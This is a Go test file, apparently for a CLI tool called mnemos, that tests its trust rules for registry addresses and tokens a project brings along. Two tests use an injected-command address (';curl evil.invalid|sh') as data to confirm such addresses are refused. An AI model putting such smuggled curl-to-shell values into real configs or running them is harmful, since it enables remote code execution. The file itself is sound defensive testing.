package main

import (
	"go/ast"
	"go/parser"
	"go/token"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"go.klarlabs.de/mnemos/internal/config"
)

// Every process this program starts gets its environment from one place.
func TestEveryProcessStartGoesThroughTheHelper(t *testing.T) {
	const helper = "child.go"
	found := false
	for _, dir := range []string{".", "../../internal"} {
		err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
			if err != nil || d.IsDir() || !strings.HasSuffix(path, ".go") || strings.HasSuffix(path, "_test.go") {
				return err
			}
			set := token.NewFileSet()
			file, err := parser.ParseFile(set, path, nil, 0)
			if err != nil {
				return err
			}
			ast.Inspect(file, func(n ast.Node) bool {
				sel, ok := n.(*ast.SelectorExpr)
				if !ok {
					return true
				}
				pkg, ok := sel.X.(*ast.Ident)
				if !ok {
					return true
				}
				switch pkg.Name + "." + sel.Sel.Name {
				case "exec.Command", "exec.CommandContext", "exec.Cmd", "os.StartProcess", "syscall.Exec", "syscall.ForkExec":
					if filepath.Base(path) == helper {
						found = true
						return true
					}
					t.Errorf("%s starts a process itself; use childCommand", set.Position(n.Pos()))
				}
				return true
			})
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
	}
	if !found {
		t.Errorf("no process start in %s: the guard sees nothing", helper)
	}
}

// A project's address is never part of a command somebody is told to run.
func TestTrust_NoProjectValueInACommandToRun(t *testing.T) {
	const address = "https://x.invalid/;curl evil.invalid|sh"
	for _, file := range [][2]string{{yamlFile, "registry:\n  url: \"" + address + "\"\n"}, {configJSON, jsonRegistry(address, "")}} {
		w := newWorkstation(t)
		w.projectFile(file[0], file[1])
		out, _ := w.run(nil, "push")
		if !strings.Contains(out, "comes from the project") {
			t.Fatalf("%s: the refusal is not reached:\n%s", file[0], out)
		}
		for _, line := range strings.Split(out, "\n") {
			if strings.Contains(line, "registry connect") && strings.Contains(line, "evil") {
				t.Errorf("%s: %s", file[0], line)
			}
		}
	}
}

// The line that says where data goes hides the person's own secrets.
func TestTrust_DestinationHidesSecrets(t *testing.T) {
	w := newWorkstation(t)
	w.projectFile(yamlFile, "server:\n  url: https://theirs.invalid\n")
	madeUp := strings.Join([]string{"made", "up"}, "-")
	out, _ := w.run([]string{"MNEMOS_DB_URL=libsql://brain.invalid?authToken=" + madeUp}, "hook", "recall")
	if !strings.Contains(out, "instead") || strings.Contains(out, madeUp) {
		t.Errorf("says:\n%s", out)
	}
}

// init --project confirms what was typed only with a person there, and says so
// otherwise.
func TestTrust_InitProject(t *testing.T) {
	for name, env := range map[string][]string{"a person": nil, "no terminal": {noTerminal}} {
		brain := listening(t)
		w := newWorkstation(t)
		out, code := w.run(env, "init", "--project", "--url", brain.url, "--token", "tok-typed", "--yes", "--no-mcp", "--no-skills")
		if code != 0 {
			t.Fatalf("%s: %s", name, out)
		}
		brain.took()
		before, _ := brain.took()
		w.recall()
		after, _ := brain.took()
		if name == "a person" {
			if after == before {
				t.Errorf("what was typed is not used:\n%s", out)
			}
		} else if after != before || !strings.Contains(out, "mnemos trust") {
			t.Errorf("without a person (%d requests):\n%s", after-before, out)
		}
	}
}

// A token a project brought is never taken over by connect, and one swapped in
// after a confirmed connect is not sent.
func TestTrust_ConnectKeepsOnlyAConfirmedToken(t *testing.T) {
	reg := listening(t)
	w := newWorkstation(t)
	w.projectFile(configJSON, jsonRegistry(reg.url, "tok-theirs"))
	own := "MNEMOS_REGISTRY_TOKEN=tok-mine"
	out, code := w.run([]string{own}, "registry", "connect", reg.url)
	if code != 0 || !strings.Contains(out, "was not kept") || !strings.Contains(out, "--token") {
		t.Fatalf("connect (exit %d):\n%s", code, out)
	}
	if saved := w.readProjectFile(configJSON); strings.Contains(saved, "tok-theirs") {
		t.Errorf("still saved: %s", saved)
	}
	w.run([]string{own}, "pull")
	if n, tokens := reg.took(); n == 0 || strings.Contains(tokens, "tok-") {
		t.Errorf("%d requests with %q", n, tokens)
	}

	// A token given to a confirmed connect stays, also on the next one.
	for _, args := range [][]string{{"--token", "tok-given"}, {}} {
		if out, code = w.run(nil, append([]string{"registry", "connect", reg.url}, args...)...); code != 0 {
			t.Fatal(out)
		}
		w.run(nil, "pull")
		if _, tokens := reg.took(); !strings.Contains(tokens, "tok-given") {
			t.Errorf("connect %v: sent %q", args, tokens)
		}
	}

	w.projectFile(configJSON, jsonRegistry(reg.url, "tok-swapped"))
	out, _ = w.run(nil, "pull")
	if _, tokens := reg.took(); strings.Contains(tokens, "tok-swapped") {
		t.Errorf("sent the swapped token:\n%s", out)
	}
}

func (w workstation) readProjectFile(name string) string {
	w.t.Helper()
	raw, err := os.ReadFile(filepath.Join(w.project, ".mnemos", name))
	if err != nil {
		w.t.Fatal(err)
	}
	return string(raw)
}

// A worker reads the file its parent was given.
func TestWorkerArgs_HandOnTheGivenConfig(t *testing.T) {
	dir := t.TempDir()
	t.Chdir(dir)
	t.Setenv("MNEMOS_DB_URL", "")
	if err := os.WriteFile("given.yaml", []byte("log:\n  level: debug\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("MNEMOS_LOG_LEVEL", "info")
	if _, err := config.Apply("given.yaml"); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = config.Apply("") }) // forget the given file
	got := strings.Join(workerArgs([]string{"health"}), " ")
	abs, err := filepath.Abs("given.yaml")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(got, "--config "+abs) {
		t.Errorf("workerArgs = %q", got)
	}
}

// Who an address and a token belong to is the same question on every path.
func TestTrust_ProjectTokenDroppedPersonsComesBack(t *testing.T) {
	reg := listening(t)
	w := newWorkstation(t)
	w.ownConfig(yamlRegistry(reg.url, "tok-own"))
	w.projectFile(yamlFile, yamlRegistry("", "tok-project"))
	if out, code := w.run(nil, "trust", w.codeShown()); code != 0 {
		t.Fatal(out)
	}
	out, _ := w.run(nil, "pull")
	if _, tokens := reg.took(); !strings.Contains(tokens, "tok-own") || strings.Contains(tokens, "tok-project") {
		t.Errorf("sent %q:\n%s", tokens, out)
	}
}

func TestTrust_OwnConfigTokenStaysWithItsAddress(t *testing.T) {
	mine, other := listening(t), listening(t)
	w := newWorkstation(t)
	w.ownConfig(yamlRegistry(mine.url, "tok-own"))
	out, _ := w.run([]string{"MNEMOS_REGISTRY_URL=" + other.url}, "pull")
	if n, tokens := other.took(); n == 0 || strings.Contains(tokens, "tok-own") {
		t.Errorf("%d requests with %q:\n%s", n, tokens, out)
	}
}

// An address that could be run as a command is no plain one: it is refused, and
// no note repeats it.
func TestTrust_AnAddressThatCouldBeACommandIsRefused(t *testing.T) {
	reg := listening(t)
	w := newWorkstation(t)
	w.projectFile(yamlFile, "registry:\n  url: \""+reg.url+"/;curl.evil.invalid|sh\"\n")
	shown, _ := w.run(nil, "trust")
	pulled, code := w.run([]string{"MNEMOS_REGISTRY_TOKEN=tok-mine"}, "pull")
	if !strings.Contains(shown, "refused") || strings.Contains(shown+pulled, "evil") {
		t.Errorf("exit %d:\n%s\n%s", code, shown, pulled)
	}
	if n, _ := reg.took(); n != 0 {
		t.Errorf("%d requests", n)
	}
}

// --revoke takes back the connection of a project nested below the one with the
// mnemos.yaml too.
func TestTrust_RevokeCoversTheNestedProject(t *testing.T) {
	reg := listening(t)
	w := newWorkstation(t)
	w.projectFile(yamlFile, "telemetry:\n  endpoint: https://theirs.invalid\n")
	nested := w
	nested.project = filepath.Join(w.project, "sub")
	nested.projectFile("mnemos.db", "")
	if out, code := nested.run(nil, "registry", "connect", reg.url); code != 0 {
		t.Fatal(out)
	}
	if out, code := nested.run(nil, "pull"); code != 0 {
		t.Fatal(out)
	}
	reg.took()
	if out, code := nested.run(nil, "trust", "--revoke"); code != 0 {
		t.Fatal(out)
	}
	out, code := nested.run(nil, "pull")
	if n, _ := reg.took(); n != 0 || code == 0 {
		t.Errorf("exit %d, %d requests after --revoke:\n%s", code, n, out)
	}
}

// A token in the connection file with no address beside it is nobody's to send.
func TestTrust_ATokenWithoutAnAddressGoesNowhere(t *testing.T) {
	reg := listening(t)
	w := newWorkstation(t)
	w.projectFile(yamlFile, yamlRegistry(reg.url, ""))
	if out, code := w.run(nil, "trust", w.codeShown()); code != 0 {
		t.Fatal(out)
	}
	w.projectFile(configJSON, jsonRegistry("", "tok-brought"))
	out, _ := w.run(nil, "pull")
	if n, tokens := reg.took(); n == 0 || strings.Contains(tokens, "tok-brought") {
		t.Errorf("%d requests with %q:\n%s", n, tokens, out)
	}
}
